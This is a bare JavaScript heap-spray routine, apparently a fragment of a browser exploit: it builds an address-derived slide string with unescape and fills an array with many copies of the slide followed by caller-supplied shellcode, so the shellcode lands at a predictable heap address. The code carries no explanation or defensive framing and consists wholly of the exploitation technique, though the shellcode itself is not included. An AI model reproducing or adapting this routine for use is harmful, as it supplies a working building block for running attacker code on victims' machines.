var memory = new Array();
function sprayHeap(shellcode, heapSprayAddr, heapBlockSize) {
  var hi = (heapSprayAddr >> 16).toString(16);
  var lo = (heapSprayAddr & 0xffff).toString(16);
  var slide = unescape("%u" + hi + "%u" + lo);
  while (slide.length < heapBlockSize) { slide += slide; }
  var cnt = (heapSprayAddr - heapBlockSize) / heapBlockSize;
  for (var i = 0; i < cnt; i++) { memory[i] = slide + shellcode; }
}
